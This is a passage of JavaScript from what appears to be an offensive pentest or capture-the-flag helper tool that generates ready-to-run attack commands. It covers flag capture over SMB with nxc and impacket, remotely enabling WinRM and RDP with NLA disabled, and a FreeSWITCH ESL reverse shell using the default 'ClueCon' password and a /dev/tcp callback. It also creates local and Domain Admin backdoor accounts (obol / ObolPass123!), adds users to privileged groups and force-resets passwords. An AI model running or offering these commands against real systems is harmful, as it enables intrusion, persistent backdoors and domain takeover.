            tool: 'nxc',
            locus: 'remote',
            done: rootFlagCaptured,
            isEducatedGuess: !hasVerifiedRootPath,
            verifiedPath: hasVerifiedRootPath,
            guessBadge: 'Educated Guess',
            variantLabel: 'Tool:',
            note: hasVerifiedRootPath
              ? 'Dumps whoami, hostname, ipconfig, and root.txt from the verified path directly from Kali.'
              : ('EDUCATED GUESS: Assumes ' + rootFlagWinPath + ' (standard Administrator Desktop) - or switch to nxc auto-search (-x) to sweep all user Desktops.'),
            variants: [
              { id: 'nxc', label: 'nxc -x', tool: 'nxc', locus: 'remote', isEducatedGuess: !hasVerifiedRootPath, verifiedPath: hasVerifiedRootPath, command: "nxc smb " + target + " " + nxcAuth + " -x '(whoami & hostname & ipconfig & type \"" + rootFlagWinPath + "\")'" },
              { id: 'nxc-search', label: 'nxc auto-find', tool: 'nxc', locus: 'remote', isEducatedGuess: false, verifiedPath: true, note: 'Self-locating one-liner: sweeps all C:\\Users\\*\\Desktop profiles (including hidden files via /a-d and Administrator.<DC> folders) for root.txt/proof.txt and prints whoami, hostname, ipconfig, and the flag.', command: "nxc smb " + target + " " + nxcAuth + " -x '(whoami & hostname & ipconfig & for /f %d in (\"dir /b /ad C:\\Users 2^>nul\") do @for /f %f in (\"dir /b /s /a-d C:\\Users\\%d\\Desktop\\*root*.txt C:\\Users\\%d\\Desktop\\*proof*.txt 2^>nul\") do @(echo --- %f --- & type %f 2>nul))'" },
              { id: 'nxc-ps', label: 'nxc -X', tool: 'nxc', locus: 'remote', isEducatedGuess: !hasVerifiedRootPath, verifiedPath: hasVerifiedRootPath, command: "nxc smb " + target + " " + nxcAuth + " -X \"whoami; hostname; ipconfig; Get-Content '" + rootFlagWinPath + "' -Force\"" },
              { id: 'psexec', label: 'psexec', tool: 'impacket-psexec', locus: 'remote', isEducatedGuess: !hasVerifiedRootPath, verifiedPath: hasVerifiedRootPath, command: "impacket-psexec '" + impacketIdent + "'" + impacketAuthFlags + " '(whoami & hostname & ipconfig & type \"" + rootFlagWinPath + "\")'" },
              { id: 'wmiexec', label: 'wmiexec', tool: 'impacket-wmiexec', locus: 'remote', isEducatedGuess: !hasVerifiedRootPath, verifiedPath: hasVerifiedRootPath, command: "impacket-wmiexec '" + impacketIdent + "'" + impacketAuthFlags + " '(whoami & hostname & ipconfig & type \"" + rootFlagWinPath + "\")'" },
              { id: 'wmiexec-ps', label: 'wmiexec -X', tool: 'impacket-wmiexec', locus: 'remote', isEducatedGuess: !hasVerifiedRootPath, verifiedPath: hasVerifiedRootPath, command: "impacket-wmiexec '" + impacketIdent + "'" + impacketAuthFlags + " 'powershell -NoP -c \"whoami; hostname; ipconfig; Get-Content \\\"" + rootFlagWinPath + "\\\" -Force\"'" },
              { id: 'atexec', label: 'atexec', tool: 'impacket-atexec', locus: 'remote', isEducatedGuess: !hasVerifiedRootPath, verifiedPath: hasVerifiedRootPath, command: "impacket-atexec '" + impacketIdent + "'" + impacketAuthFlags + " '(whoami & hostname & ipconfig & type \"" + rootFlagWinPath + "\")'" }
            ]
          }
        ]
      }, deckVariantSel));

      flagLanes.push(pcMakeLane({
        id: 'root-enable-winrm',
        actionId: 'flag-hunt-root-windows',
        title: 'Enable WinRM Remotely -> Evil-WinRM Proof',
        sub: '445 -> 5985 · Opens WinRM when closed',
        locked: !(hasUnfilteredAdmin && hasSmb),
        lockReason: !isAdmin ? 'Needs Admin' : (uacFilteredAdmin ? 'UAC-Filtered (Use RDP / RunAs)' : 'Port 445 Closed'),
        done: rootFlagOnHost,
        steps: [
          {
            id: 'enable-winrm-step',
            label: 'Enable WinRM Listener & Firewall Port 5985',
            tool: 'nxc',
            locus: 'remote',
            done: hasFact('host.winrm_enabled') || hasWinrm,
            note: 'Configures WinRM AllowAutoConfig + IPv4Filter in Registry, sets LocalAccountTokenFilterPolicy=1, opens TCP 5985, restarts WinRM, and initializes PSRemoting as SYSTEM (avoids WMI Set-WSManQuickConfig Access Denied).',
            variants: [
              { id: 'nxc', label: 'nxc smb -x', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + nxcAuth + " -x '" + winrmEnableWinCmd + "'" },
              { id: 'psexec', label: 'psexec', tool: 'impacket-psexec', locus: 'remote', command: "impacket-psexec '" + impacketIdent + "'" + impacketAuthFlags + " '" + winrmEnableWinCmd + "'" },
              { id: 'wmiexec', label: 'wmiexec', tool: 'impacket-wmiexec', locus: 'remote', command: "impacket-wmiexec '" + impacketIdent + "'" + impacketAuthFlags + " '" + winrmEnableWinCmd + "'" }
            ]
          },
          {
            id: 'connect-winrm-step',
            label: 'Connect Interactive Evil-WinRM Session',
            tool: 'evil-winrm',
            locus: 'remote',
            done: hasFact('winrm.authenticated') && hasWinShell,
            note: 'Opens an interactive PowerShell session over port 5985.',
            command: "evil-winrm " + evilWinrmAuth
          },
          {
            id: 'proof-winrm-step',
            label: 'Capture Proof Inside Evil-WinRM',
            tool: 'powershell',
            locus: 'onhost',
            done: rootFlagOnHost,
            isEducatedGuess: !(hasVerifiedLocalPath && hasVerifiedRootPath),
            verifiedPath: !!(hasVerifiedLocalPath && hasVerifiedRootPath),
            guessBadge: 'Educated Guess',
            variantLabel: 'Shell:',
            note: 'Run inside Evil-WinRM (PowerShell or cmd.exe) to print identity, IP, and both flags.',
            variants: winProofVariants([userFlagWinPath, rootFlagWinPath], true, hasVerifiedLocalPath && hasVerifiedRootPath)
          }
        ]
      }, deckVariantSel));

      flagLanes.push(pcMakeLane({
        id: 'root-enable-rdp',
        actionId: 'flag-hunt-root-windows',
        title: 'Enable RDP + Firewall Remotely -> xfreerdp3 Proof',
        sub: '445 -> 3389 · Opens GUI Desktop',
        locked: !(hasUnfilteredAdmin && hasSmb),
        lockReason: !isAdmin ? 'Needs Admin' : (uacFilteredAdmin ? 'UAC-Filtered (Use RDP / RunAs)' : 'Port 445 Closed'),
        done: rootFlagOnHost,
        steps: [
          {
            id: 'enable-rdp-step',
            label: 'Enable RDP, Disable NLA & Open Firewall Port 3389',
            tool: 'nxc',
            locus: 'remote',
            done: hasFact('host.rdp_enabled') || hasRdp,
            note: 'Enables Terminal Services, disables NLA, allows PtH/restricted admin, starts TermService, and opens port 3389.',
            variants: [
              { id: 'nxc', label: 'nxc smb -x', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + nxcAuth + " -x '" + rdpEnableWinCmd + "'" },
              { id: 'psexec', label: 'psexec', tool: 'impacket-psexec', locus: 'remote', command: "impacket-psexec '" + impacketIdent + "'" + impacketAuthFlags + " '" + rdpEnableWinCmd + "'" },
              { id: 'wmiexec', label: 'wmiexec', tool: 'impacket-wmiexec', locus: 'remote', command: "impacket-wmiexec '" + impacketIdent + "'" + impacketAuthFlags + " '" + rdpEnableWinCmd + "'" }
            ]
          },
          {
            id: 'connect-rdp-step',
            label: 'Launch Interactive RDP Session (xfreerdp3)',
            tool: 'xfreerdp3',
            locus: 'remote',
            done: hasFact('rdp.authenticated'),
            note: 'Opens a graphical desktop session (/tls:seclevel:0 supports legacy Server 2008 R2 / 2012 TLS 1.0 as well as modern hosts; switch to /sec:rdp if TLS is disabled).',
            variants: [
              { id: 'xfreerdp-tls', label: 'xfreerdp3', tool: 'xfreerdp3', locus: 'remote', command: "xfreerdp3 " + xfreerdpAuth + " /cert:ignore /tls:seclevel:0 +clipboard /dynamic-resolution /drive:share,." },
              { id: 'xfreerdp-sec-rdp', label: 'xfreerdp3 /sec:rdp', tool: 'xfreerdp3', locus: 'remote', note: 'Forces classic RDP encryption (no TLS handshake) once Step 1 has set UserAuthentication=0.', command: "xfreerdp3 " + xfreerdpAuth + " /cert:ignore /sec:rdp /tls:seclevel:0 +clipboard /dynamic-resolution /drive:share,." }
            ]
          },
          {
            id: 'proof-rdp-step',
            label: 'Capture Proof in RDP Shell',
            tool: 'cmd',
            locus: 'onhost',
            done: rootFlagOnHost,
            isEducatedGuess: !(hasVerifiedLocalPath && hasVerifiedRootPath),
            verifiedPath: !!(hasVerifiedLocalPath && hasVerifiedRootPath),
            guessBadge: 'Educated Guess',
            variantLabel: 'Shell:',
            note: 'Run inside cmd.exe or PowerShell on the RDP desktop.',
            variants: winProofVariants([userFlagWinPath, rootFlagWinPath], false, hasVerifiedLocalPath && hasVerifiedRootPath)
          }
        ]
      }, deckVariantSel));
    }

    if (isLinux) {
      flagLanes.push(pcMakeLane({
        id: 'linux-user-ssh',
        actionId: 'flag-hunt-linux',
        title: 'User Flag via SSH (One-Shot or Interactive)',
        sub: 'Port 22 · Linux Foothold Proof',
        locked: !(hasSsh && (hasCred || hasLinShell)),
        lockReason: !hasSsh ? 'Port 22 Closed' : 'Requires Credential or Shell',
        done: localFlagCaptured,
        steps: [
          {
            id: 'lin-user-grab',
            label: 'Connect & Capture Linux User Flag Proof',
            tool: 'ssh',
            locus: 'remote',
            done: localFlagCaptured,
            note: 'Captures whoami, id, hostname, ip addr, and user.txt / local.txt.',
            variants: [
              { id: 'ssh-oneliner', label: 'ssh one-liner', tool: 'ssh', locus: 'remote', command: "ssh " + activeUser + "@" + target + " 'whoami; id; hostname; ip -4 a; find /home /root -name \"user.txt\" -o -name \"local.txt\" 2>/dev/null -exec head -n 5 {} +'" },
              { id: 'ssh-interactive', label: 'ssh interactive', tool: 'ssh', locus: 'remote', command: "ssh " + activeUser + "@" + target }
            ]
          }
        ]
      }, deckVariantSel));

      flagLanes.push(pcMakeLane({
        id: 'linux-root-proof',
        actionId: 'flag-hunt-root-linux',
        title: 'Root Flag & Proof Capture',
        sub: 'Linux Root Shell Proof',
        locked: !hasRoot,
        lockReason: 'Requires Root (UID 0 or sudo)',
        done: rootFlagCaptured,
        steps: [
          {
            id: 'lin-root-grab',
            label: 'Capture Linux Root Proof',
            tool: 'sh',
            locus: 'onhost',
            done: rootFlagCaptured,
            note: 'Prints root identity, network addresses, and both flags in one frame.',
            variants: [
              { id: 'sudo-sh', label: 'sudo -n sh', tool: 'sudo', locus: 'onhost', command: "sudo -n sh -c 'whoami; id; hostname; ip -4 a; cat /root/root.txt /root/proof.txt 2>/dev/null'" },
              { id: 'root-proof', label: 'root shell proof', tool: 'sh', locus: 'onhost', command: "whoami; id; hostname; ip -4 a; cat /root/root.txt /root/proof.txt 2>/dev/null" },
              { id: 'both-flags', label: 'both flags (2 IP blocks)', tool: 'sh', locus: 'onhost', command: "whoami; id; hostname; ip -4 a; find /home /var /srv /opt -maxdepth 4 \\( -name user.txt -o -name local.txt \\) -exec echo '--- {} ---' \\; -exec head -n 5 {} \\; 2>/dev/null; echo ''; whoami; id; hostname; ip -4 a; find /root -maxdepth 2 \\( -name root.txt -o -name proof.txt \\) -exec echo '--- {} ---' \\; -exec head -n 5 {} \\; 2>/dev/null" }
            ]
          }
        ]
      }, deckVariantSel));
    }

    // Tab 2: Get On Host (shells)
    var shellLanes = [
      pcMakeLane({
        id: 'shell-winrm',
        actionId: 'win-interactive-shell',
        title: 'Interactive WinRM Shell (Evil-WinRM)',
        sub: 'Port 5985 / 5986 · Full PowerShell Session',
        locked: !(hasWinrm && hasCred && hasSecretForAuth),
        lockReason: !hasWinrm ? 'Port 5985 Closed' : 'Requires Credential',
        done: hasFact('winrm.authenticated') && hasWinShell,
        steps: [
          {
            id: 'winrm-connect',
            label: 'Connect Interactive WinRM Session',
            tool: 'evil-winrm',
            locus: 'remote',
            done: hasFact('winrm.authenticated') && hasWinShell,
            note: 'Spawns an interactive PowerShell session with upload/download support.',
            variants: [
              { id: 'evil-winrm', label: 'evil-winrm', tool: 'evil-winrm', locus: 'remote', command: "evil-winrm " + evilWinrmAuth },
              { id: 'impacket-rc', label: 'impacket-rc', tool: 'nxc', locus: 'remote', command: "nxc winrm " + target + " " + nxcAuth + " -X '$PSVersionTable'" }
            ]
          }
        ]
      }, deckVariantSel),

      pcMakeLane({
        id: 'shell-rdp',
        actionId: 'win-interactive-shell',
        title: 'Graphical Desktop Session (xfreerdp3)',
        sub: 'Port 3389 · Full Windows GUI',
        locked: !(hasRdp && hasCred && hasSecretForAuth),
        lockReason: !hasRdp ? 'Port 3389 Closed' : 'Requires Credential',
        done: hasFact('rdp.authenticated'),
        steps: [
          {
            id: 'rdp-connect',
            label: 'Launch FreeRDP Desktop',
            tool: 'xfreerdp3',
            locus: 'remote',
            done: hasFact('rdp.authenticated'),
            note: 'Opens an interactive Windows desktop and mounts your current working directory as \\\\tsclient\\share (/tls:seclevel:0 supports legacy Server 2008 R2 / 2012 TLS 1.0 as well as modern hosts).',
            variants: [
              { id: 'xfreerdp-pass', label: 'password + drive', tool: 'xfreerdp3', locus: 'remote', command: "xfreerdp3 /v:" + target + " /u:'" + activeUser + "' /p:'" + (password || '{{password}}') + "' /d:'" + (rdpDomainVal || '.') + "' /cert:ignore /tls:seclevel:0 +clipboard /dynamic-resolution /drive:share,." },
              { id: 'xfreerdp-clip', label: 'clipboard only', tool: 'xfreerdp3', locus: 'remote', command: "xfreerdp3 /v:" + target + xfreerdpDomFlag + " /u:'" + activeUser + "' /p:'" + (password || '{{password}}') + "' /cert:ignore /tls:seclevel:0 +clipboard /dynamic-resolution" },
              { id: 'xfreerdp-pth', label: 'PtH /pth', tool: 'xfreerdp3', locus: 'remote', command: "xfreerdp3 /v:" + target + xfreerdpDomFlag + " /u:'" + activeUser + "' /pth:" + (activeHash || '{{nthash}}') + " /cert:ignore /tls:seclevel:0 +clipboard /dynamic-resolution /drive:share,." },
              { id: 'xfreerdp-sec-rdp', label: '/sec:rdp', tool: 'xfreerdp3', locus: 'remote', note: 'Forces classic RDP encryption (no TLS handshake) when NLA is disabled on legacy targets.', command: "xfreerdp3 " + xfreerdpAuth + " /cert:ignore /sec:rdp /tls:seclevel:0 +clipboard /dynamic-resolution /drive:share,." }
            ],
            selectedVariantId: useHashAuth ? 'xfreerdp-pth' : 'xfreerdp-pass'
          }
        ]
      }, deckVariantSel),

      pcMakeLane({
        id: 'shell-admin-exec',
        actionId: 'lateral-exec',
        title: 'Admin Remote Shell Over SMB/RPC (Port 445/135)',
        sub: 'Works even when WinRM (5985) and RDP (3389) are closed',
        locked: !(hasUnfilteredAdmin && hasSmb),
        lockReason: !isAdmin ? 'Needs Admin' : (uacFilteredAdmin ? 'UAC-Filtered (Use RDP / RunAs)' : 'Port 445 Closed'),
        done: hasInteractiveAdminShell,
        steps: [
          {
            id: 'admin-exec-connect',
            label: 'Spawn Admin / SYSTEM Shell',
            tool: 'impacket-psexec',
            locus: 'remote',
            done: hasInteractiveAdminShell,
            note: 'Switch between PsExec (full interactive SYSTEM cmd.exe), WMI (no service creation), SMBExec, or NetExec one-liners.',
            variants: [
              { id: 'psexec', label: 'psexec', tool: 'impacket-psexec', locus: 'remote', command: "impacket-psexec '" + impacketIdent + "'" + impacketAuthFlags },
              { id: 'wmiexec', label: 'wmiexec', tool: 'impacket-wmiexec', locus: 'remote', command: "impacket-wmiexec '" + impacketIdent + "'" + impacketAuthFlags },
              { id: 'smbexec', label: 'smbexec', tool: 'impacket-smbexec', locus: 'remote', command: "impacket-smbexec '" + impacketIdent + "'" + impacketAuthFlags },
              { id: 'nxc', label: 'nxc smb -x', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + nxcAuth + " -x 'whoami /all'" }
            ]
          }
        ]
      }, deckVariantSel),

      pcMakeLane({
        id: 'shell-unlock-winrm',
        actionId: 'win-interactive-shell',
        title: 'Unlock WinRM Remotely -> Connect (2 Steps)',
        sub: '445 -> 5985 · Enables WinRM Listener + PSRemoting',
        locked: !(hasUnfilteredAdmin && hasSmb),
        lockReason: !isAdmin ? 'Needs Admin' : (uacFilteredAdmin ? 'UAC-Filtered (Use RDP / RunAs)' : 'Port 445 Closed'),
        done: hasFact('host.winrm_enabled') && hasFact('winrm.authenticated'),
        steps: [
          {
            id: 'unlock-winrm-cmd',
            label: 'Enable WinRM Listener & Firewall Port 5985',
            tool: 'nxc',
            locus: 'remote',
            done: hasFact('host.winrm_enabled'),
            note: 'Configures WinRM AllowAutoConfig + IPv4Filter in Registry, sets LocalAccountTokenFilterPolicy=1, opens TCP 5985, restarts WinRM, and initializes PSRemoting as SYSTEM.',
            variants: [
              { id: 'nxc', label: 'nxc smb -x', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + nxcAuth + " -x '" + winrmEnableWinCmd + "'" },
              { id: 'psexec', label: 'psexec', tool: 'impacket-psexec', locus: 'remote', command: "impacket-psexec '" + impacketIdent + "'" + impacketAuthFlags + " '" + winrmEnableWinCmd + "'" },
              { id: 'wmiexec', label: 'wmiexec', tool: 'impacket-wmiexec', locus: 'remote', command: "impacket-wmiexec '" + impacketIdent + "'" + impacketAuthFlags + " '" + winrmEnableWinCmd + "'" }
            ]
          },
          {
            id: 'unlock-winrm-connect',
            label: 'Connect Interactive Evil-WinRM Shell',
            tool: 'evil-winrm',
            locus: 'remote',
            done: hasFact('winrm.authenticated'),
            note: 'Log into your newly enabled WinRM service.',
            command: "evil-winrm " + evilWinrmAuth
          }
        ]
      }, deckVariantSel),

      pcMakeLane({
        id: 'shell-unlock-rdp',
        actionId: 'win-interactive-shell',
        title: 'Unlock RDP + Firewall Remotely -> Connect (2 Steps)',
        sub: '445 -> 3389 · Enables TermService + Disables NLA',
        locked: !(hasUnfilteredAdmin && hasSmb),
        lockReason: !isAdmin ? 'Needs Admin' : (uacFilteredAdmin ? 'UAC-Filtered (Use RDP / RunAs)' : 'Port 445 Closed'),
        done: hasFact('host.rdp_enabled') && hasFact('rdp.authenticated'),
        steps: [
          {
            id: 'unlock-rdp-cmd',
            label: 'Enable RDP, Disable NLA & Firewall Port 3389',
            tool: 'nxc',
            locus: 'remote',
            done: hasFact('host.rdp_enabled'),
            note: 'Sets fDenyTSConnections=0, UserAuthentication=0, DisableRestrictedAdmin=0, starts TermService, and opens TCP 3389.',
            variants: [
              { id: 'nxc', label: 'nxc smb -x', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + nxcAuth + " -x '" + rdpEnableWinCmd + "'" },
              { id: 'psexec', label: 'psexec', tool: 'impacket-psexec', locus: 'remote', command: "impacket-psexec '" + impacketIdent + "'" + impacketAuthFlags + " '" + rdpEnableWinCmd + "'" },
              { id: 'wmiexec', label: 'wmiexec', tool: 'impacket-wmiexec', locus: 'remote', command: "impacket-wmiexec '" + impacketIdent + "'" + impacketAuthFlags + " '" + rdpEnableWinCmd + "'" }
            ]
          },
          {
            id: 'unlock-rdp-connect',
            label: 'Connect Graphical Desktop (xfreerdp3)',
            tool: 'xfreerdp3',
            locus: 'remote',
            done: hasFact('rdp.authenticated'),
            note: 'Launches xfreerdp3 against the newly opened RDP port (/tls:seclevel:0 supports legacy TLS 1.0 as well as modern hosts).',
            variants: [
              { id: 'xfreerdp-tls', label: 'xfreerdp3', tool: 'xfreerdp3', locus: 'remote', command: "xfreerdp3 " + xfreerdpAuth + " /cert:ignore /tls:seclevel:0 +clipboard /dynamic-resolution /drive:share,." },
              { id: 'xfreerdp-sec-rdp', label: 'xfreerdp3 /sec:rdp', tool: 'xfreerdp3', locus: 'remote', note: 'Forces classic RDP encryption (no TLS handshake) once Step 1 has set UserAuthentication=0.', command: "xfreerdp3 " + xfreerdpAuth + " /cert:ignore /sec:rdp /tls:seclevel:0 +clipboard /dynamic-resolution /drive:share,." }
            ]
          }
        ]
      }, deckVariantSel),

      pcMakeLane({
        id: 'shell-ssh',
        actionId: 'fix-no-tty',
        title: 'Linux SSH Interactive Shell',
        sub: 'Port 22 · Password or SSH Private Key',
        locked: !(hasSsh && hasCred && (isLinux || !hasFact('os.windows'))),
        lockReason: (hasFact('os.windows') && !isLinux) ? 'Linux Target Only' : (!hasSsh ? 'Port 22 Closed' : 'Requires Credential'),
        done: hasFact('ssh.authenticated') && hasLinShell,
        steps: [
          {
            id: 'ssh-connect-step',
            label: 'Open Interactive SSH Session',
            tool: 'ssh',
            locus: 'remote',
            done: hasFact('ssh.authenticated') && hasLinShell,
            note: 'Connects to SSH using password, private key, or sshpass.',
            variants: [
              { id: 'ssh', label: 'ssh', tool: 'ssh', locus: 'remote', command: "ssh " + activeUser + "@" + target },
              { id: 'ssh-key', label: 'ssh -i key', tool: 'ssh', locus: 'remote', command: "ssh -i id_rsa " + activeUser + "@" + target },
              { id: 'sshpass', label: 'sshpass', tool: 'sshpass', locus: 'remote', command: "sshpass -p '" + (password || '{{password}}') + "' ssh -o StrictHostKeyChecking=no " + activeUser + "@" + target }
            ]
          }
        ]
      }, deckVariantSel)
    ];

    if (hasFreeswitchEsl) {
      var eslPsB64 = (ctx.ps_revshell_b64 && String(ctx.ps_revshell_b64).indexOf('{{') < 0) ? ctx.ps_revshell_b64 : '{{ps_revshell_b64}}';
      var eslWinCmd = "printf '%s\\n' 'auth ClueCon' '' 'bgapi system powershell -NoP -Ep Bypass -e " + eslPsB64 + "' '' 'exit' '' | nc -w 3 -nv " + target + " 8021";
      var eslLinCmd = "printf '%s\\n' 'auth ClueCon' '' 'bgapi system bash -c \"bash -i >& /dev/tcp/" + lhost + "/" + lport + " 0>&1\"' '' 'exit' '' | nc -w 3 -nv " + target + " 8021";
      var eslPy3Cmd = "python3 -c 'import socket\ns=socket.create_connection((\"" + target + "\",8021),8)\ns.recv(4096)\ns.sendall(b\"auth ClueCon\\n\\n\")\ns.recv(4096)\ns.sendall(b\"bgapi system powershell -NoP -Ep Bypass -e " + eslPsB64 + "\\n\\n\")\ns.sendall(b\"exit\\n\\n\")\nprint(s.recv(4096).decode(errors=\"replace\"))\ns.close()'";
      var eslCallbackVariants = isLinuxOnly
        ? [
            { id: 'esl-bash-nc', label: 'Linux Bash TCP', tool: 'nc', locus: 'remote', command: eslLinCmd },
            { id: 'esl-ps-nc', label: 'Windows PowerShell', tool: 'nc', locus: 'remote', command: eslWinCmd },
            { id: 'esl-ps-py3', label: 'Python 3 PowerShell', tool: 'python3', locus: 'remote', command: eslPy3Cmd }
          ]
        : [
            { id: 'esl-ps-nc', label: 'Windows PowerShell', tool: 'nc', locus: 'remote', command: eslWinCmd },
            { id: 'esl-ps-py3', label: 'Python 3 PowerShell', tool: 'python3', locus: 'remote', command: eslPy3Cmd },
            { id: 'esl-bash-nc', label: 'Linux Bash TCP', tool: 'nc', locus: 'remote', command: eslLinCmd }
          ];
      shellLanes.unshift(pcMakeLane({
        id: 'shell-freeswitch-callback',
        actionId: 'freeswitch-esl',
        title: 'FreeSWITCH ESL Reverse Shell Callback (Port 8021)',
        sub: hasFact('access.command_exec') ? 'One-shot command exec verified; launch your interactive callback shell' : 'Port 8021 · Start listener then trigger async bgapi callback',
        locked: false,
        done: hasShell,
        steps: [
          {
            id: 'esl-listener-step',
            label: 'Start Reverse Shell Catcher (Penelope -U -p)',
            tool: 'penelope',
            locus: 'remote',
            done: hasShell,
            note: 'Start your listener first (use -U on Windows PowerShell callbacks so Readline does not truncate lines).',
            variants: [
              { id: 'penelope-u', label: 'penelope -U -p', tool: 'penelope', locus: 'remote', command: 'sudo penelope -U -p ' + lport },
              { id: 'rlwrap-nc', label: 'rlwrap nc', tool: 'nc', locus: 'remote', command: 'rlwrap -cAr nc -lvnp ' + lport },
              { id: 'nc-plain', label: 'nc -lvnp', tool: 'nc', locus: 'remote', command: 'nc -lvnp ' + lport }
            ]
          },
          {
            id: 'esl-callback-step',
            label: 'Trigger FreeSWITCH ESL Background Callback',
            tool: 'nc',
            locus: 'remote',
            done: hasShell,
            note: 'Sends bgapi reverse shell over port 8021 and exits the ESL socket cleanly with -w 3.',
            variants: eslCallbackVariants
          }
        ]
      }, deckVariantSel));
    }

    // Tab 3: Persistence & Accounts
    var obolCreated = credsAvail.some(function (c) { return c && String(c.username || '').toLowerCase() === 'obol'; });
    var persistenceLanes = [
      pcMakeLane({
        id: 'persist-local-admin',
        actionId: 'lateral-exec',
        title: 'Create Local Admin Backdoor (obol / ObolPass123!)',
        sub: 'Mints a clean cleartext Admin + RDP + WinRM user even when you only have an NTHash',
        locked: !(!isLinuxOnly && isAdmin && (hasSmb || hasWinShell)),
        lockReason: isLinuxOnly ? 'Windows Target Only' : (!isAdmin ? 'Needs Admin' : 'Port 445 Closed'),
        done: obolCreated,
        steps: [
          {
            id: 'create-local-obol',
            label: 'Create Local Admin User (obol)',
            tool: 'nxc',
            locus: 'remote',
            done: obolCreated,
            note: 'Creates obol / ObolPass123! and adds to Administrators, Remote Desktop Users, and Remote Management Users.',
            variants: [
              { id: 'nxc', label: 'nxc smb -x', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + nxcAuth + " -x '(net user obol ObolPass123! /add & net localgroup Administrators obol /add & net localgroup \"Remote Desktop Users\" obol /add & net localgroup \"Remote Management Users\" obol /add)'" },
              { id: 'wmiexec', label: 'wmiexec', tool: 'impacket-wmiexec', locus: 'remote', command: "impacket-wmiexec '" + impacketIdent + "'" + impacketAuthFlags + " '(net user obol ObolPass123! /add & net localgroup Administrators obol /add & net localgroup \"Remote Desktop Users\" obol /add & net localgroup \"Remote Management Users\" obol /add)'" },
              { id: 'onhost-cmd', label: 'On-Host cmd.exe', tool: 'cmd', locus: 'onhost', command: '(net user obol ObolPass123! /add & net localgroup Administrators obol /add & net localgroup "Remote Desktop Users" obol /add & net localgroup "Remote Management Users" obol /add)' }
            ]
          },
          {
            id: 'validate-local-obol',
            label: 'Validate New obol Local Admin Account',
            tool: 'nxc',
            locus: 'remote',
            done: obolCreated && credsPass.some(function (c) { return c && String(c.username || '').toLowerCase() === 'obol'; }),
            note: 'Confirms Pwn3d! with your new cleartext backdoor credentials.',
            command: "nxc smb " + target + " -u obol -p 'ObolPass123!' --local-auth"
          }
        ]
      }, deckVariantSel),

      pcMakeLane({
        id: 'persist-domain-admin',
        actionId: 'own-domain-pth',
        title: 'Create Domain Admin Backdoor (obol / ObolPass123!)',
        sub: 'Creates a domain-wide Admin account in Active Directory',
        locked: !((isAdmin || hasAclLead) && isDc),
        lockReason: !isDc ? 'Requires Domain Controller / AD' : 'Needs Domain Admin or Writable ACL',
        done: obolCreated && isDc,
        steps: [
          {
            id: 'create-domain-obol',
            label: 'Create Domain Admin User (obol)',
            tool: 'nxc',
            locus: 'remote',
            done: obolCreated && isDc,
            note: 'Creates domain user obol and adds to Domain Admins, Remote Desktop Users, and Remote Management Users.',
            variants: [
              { id: 'nxc-domain', label: 'nxc smb -x', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + nxcAuth + " -x '(net user obol ObolPass123! /add /domain & net group \"Domain Admins\" obol /add /domain & net localgroup \"Remote Desktop Users\" obol /add & net localgroup \"Remote Management Users\" obol /add)'" },
              { id: 'bloodyad', label: 'bloodyAD', tool: 'bloodyAD', locus: 'remote', command: "bloodyAD " + bloodyAuth + " add user obol 'ObolPass123!' && bloodyAD " + bloodyAuth + " add groupMember 'Domain Admins' obol" },
              { id: 'onhost-domain', label: 'On-Host cmd.exe', tool: 'cmd', locus: 'onhost', command: '(net user obol ObolPass123! /add /domain & net group "Domain Admins" obol /add /domain)' }
            ]
          },
          {
            id: 'validate-domain-obol',
            label: 'Validate obol Domain Admin Account',
            tool: 'nxc',
            locus: 'remote',
            done: obolCreated && isDc,
            note: 'Validates Domain Admin access over SMB.',
            command: "nxc smb " + target + " -u obol -p 'ObolPass123!'" + (domain ? (" -d " + domain) : '')
          }
        ]
      }, deckVariantSel),

      pcMakeLane({
        id: 'persist-group-elevate',
        actionId: 'ad-path-manual',
        title: 'Add Existing User to Admin / RDP / WinRM Groups',
        sub: 'Elevates an existing compromised account without creating a new user',
        locked: !(!isLinuxOnly && (isAdmin || hasAclLead) && (hasSmb || isDc || hasWinShell)),
        lockReason: isLinuxOnly ? 'Windows / AD Target Only' : (!(isAdmin || hasAclLead) ? 'Needs Admin or Group Write ACL' : 'Port 445 Closed'),
        done: false,
        steps: [
          {
            id: 'group-elevate-step',
            label: 'Add User to Privileged Groups',
            tool: 'nxc',
            locus: 'remote',
            done: false,
            note: 'Grants Administrators, Remote Desktop Users, or Domain Admins membership.',
            variants: [
              { id: 'nxc-local', label: 'nxc (Local)', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + nxcAuth + " -x '(net localgroup Administrators \"" + activeUser + "\" /add & net localgroup \"Remote Desktop Users\" \"" + activeUser + "\" /add & net localgroup \"Remote Management Users\" \"" + activeUser + "\" /add)'" },
              { id: 'bloodyad-da', label: 'bloodyAD (Domain)', tool: 'bloodyAD', locus: 'remote', command: "bloodyAD " + bloodyAuth + " add groupMember 'Domain Admins' '" + activeUser + "'" },
              { id: 'rpcclient-grp', label: 'rpcclient', tool: 'rpcclient', locus: 'remote', command: "rpcclient " + smbClientAuth + " " + target + " -c 'adddomgroupmem 0x200 {{target_rid}}'" },
              { id: 'onhost-localgrp', label: 'On-Host cmd', tool: 'cmd', locus: 'onhost', command: 'net localgroup Administrators "' + activeUser + '" /add && net localgroup "Remote Desktop Users" "' + activeUser + '" /add' }
            ]
          }
        ]
      }, deckVariantSel),

      pcMakeLane({
        id: 'persist-pass-reset',
        actionId: 'ad-path-manual',
        title: 'Force-Reset Account Password (ObolPass123!)',
        sub: 'Exploits ForceChangePassword / GenericAll / Admin rights',
        locked: !(!isLinuxOnly && (isAdmin || hasAclLead || hasForceChangePw) && (hasSmb || isDc)),
        lockReason: isLinuxOnly ? 'Windows / AD Target Only' : (!(isAdmin || hasAclLead || hasForceChangePw) ? 'Needs Admin or ForceChangePassword ACL' : 'Port 445 / 389 Closed'),
        done: false,
        steps: [
          {
            id: 'pass-reset-step',
            label: 'Reset Target Password (ObolPass123!)',
            tool: 'bloodyAD',
            locus: 'remote',
            done: false,
            note: 'Sets a known cleartext password on the target account.',
            variants: [
